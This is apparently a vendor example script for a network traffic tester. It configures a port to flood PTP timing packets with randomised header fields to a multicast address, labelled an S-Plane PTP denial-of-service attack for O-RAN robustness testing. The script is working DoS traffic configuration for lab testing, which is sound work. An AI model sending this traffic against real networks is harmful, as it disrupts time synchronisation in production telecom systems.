################################################################
#
#                   S-PLANE PTP DOS ATTACK
#
# This script shows you how to do S-Plane PTP DoS attack
#
# What this script example does:
# 1. Connect to a tester
# 2. Reserve and reset a port
# 3. Configure the attack stream, either from an .xpc file or natively
# 4. Send the attack traffic for the configured duration
# 5. Release the port
#
################################################################

import asyncio
import logging
import sys
from pathlib import Path

from xoa_driver import enums, modules, utils
from xoa_driver.hlfuncs import config_io, headers
from xoa_driver.misc import Hex

sys.path.insert(0, str(next(p for p in Path(__file__).resolve().parents if (p / "xoa_common").is_dir())))
from xoa_common import connect, reserved_ports, setup_logging  # noqa: E402

# ---------------------------
# CONFIGURATION
# ---------------------------
CHASSIS_IP = "demo.xenanetworks.com"
USERNAME = "oran_dos"
PORT = "7/0"
XPC_MODE = True
DURATION = 10
XPC_FILENAME = "ptp_dos.xpc"


async def s_plane_ptp_dos(
    chassis_ip: str, port_str: str, username: str, xpc_mode: bool, duration: int, xpc_filename: str
) -> None:

    _mid = int(port_str.split("/")[0])

    logging.info("#####################################################################")
    logging.info("Test:               S-Plane PTP DoS Attack")
    logging.info(f"Chassis:            {chassis_ip}")
    logging.info(f"Username:           {username}")
    logging.info(f"Port:               {port_str}")
    logging.info(f"XPC mode:           {xpc_mode}")
    logging.info(f"Test Duration:      {duration} sec")
    logging.info("#####################################################################")

    # Establish connection to a Valkyrie tester using Python context manager
    # The connection will be automatically terminated when it is out of the block
    async with connect(chassis_ip, username) as tester:
        # Access the module on the tester
        module = tester.modules.obtain(_mid)

        if isinstance(module, modules.E100ChimeraModule):
            return None  # commands which used in this example are not supported by Chimera Module

        # Forcibly reserve the TX port and reset it. It is released when the block exits.
        logging.info(f"Reserve port {port_str}")
        async with reserved_ports(tester, [port_str]) as (port,):
            await asyncio.sleep(2)

            if xpc_mode:
                # Configure port from .xpc file
                logging.info(f"Load {xpc_filename}")
                await config_io.load_port_config(tester=tester, port=port, path=xpc_filename)
            else:
                logging.info("Configure port and stream")
                # Configure port using native python
                await port.max_header_length.set(max_header_length=256)  # Port's max header length = 128
                stream = await port.streams.create()  # create a stream on the port

                # Prepare packet header data
                eth = headers.Ethernet()
                eth.dst_mac = "0100.5e00.0181"
                eth.src_mac = "0030.051d.1e27"
                eth.ethertype = headers.EtherType.IPv4

                ipv4 = headers.IPV4()
                ipv4.src = "10.10.100.5"
                ipv4.dst = "224.0.1.129"
                ipv4.proto = headers.IPProtocol.UDP

                udp = headers.UDP()
                udp.src_port = 319
                udp.dst_port = 319
                udp.length = 132

                ptp = headers.PTP()

                await utils.apply(
                    stream.comment.set(comment="S-Plane PTP DoS Attack"),  # stream description
                    stream.rate.fraction.set(stream_rate_ppm=100_000),  # rate in ppm, 10%=100_000, 100%=1_000_000
                    stream.burst.burstiness.set(size=0, density=100),  # non-burst, burst size = 0, burst density = 100%
                    stream.packet.header.protocol.set(
                        segments=[
                            enums.ProtocolOption.ETHERNET,
                            enums.ProtocolOption.IP,
                            enums.ProtocolOption.UDP,
                            enums.ProtocolOption.RAW_124,
                        ]
                    ),  # stream header, Ethernet | IPv4 | UDP | RAW86
                    stream.packet.header.data.set(hex_data=Hex(str(eth) + str(ipv4) + str(udp) + str(ptp))),
                    stream.packet.length.set(length_type=enums.LengthType.FIXED, min_val=170, max_val=170),
                    stream.payload.content.set(payload_type=enums.PayloadType.INC8, hex_data=Hex("00")),
                    stream.tpld_id.set(test_payload_identifier=-1),
                    stream.insert_packets_checksum.set_on(),
                    stream.enable.set_on(),
                )

                await stream.packet.header.modifiers.configure(1)  # create one modifier and configure
                mod0 = stream.packet.header.modifiers.obtain(0)  # access the created modifier
                # configure the modifier
                # place the modifier on header position 6
                await mod0.specification.set(
                    position=6, mask=Hex("FFFF0000"), action=enums.ModifierAction.RANDOM, repetition=1
                )
                await mod0.range.set(min_val=0, step=1, max_val=65535)

            # start traffic
            logging.info("Start traffic")
            await port.traffic.state.set_start()
            # test duration
            for i in range(duration):
                logging.info("." * (i + 1))
                await asyncio.sleep(1)
            # stop traffic
            logging.info("Stop traffic")
            await port.traffic.state.set_stop()

        logging.info("Done")


async def main() -> None:
    setup_logging()
    await s_plane_ptp_dos(CHASSIS_IP, PORT, USERNAME, XPC_MODE, DURATION, XPC_FILENAME)


if __name__ == "__main__":
    asyncio.run(main())
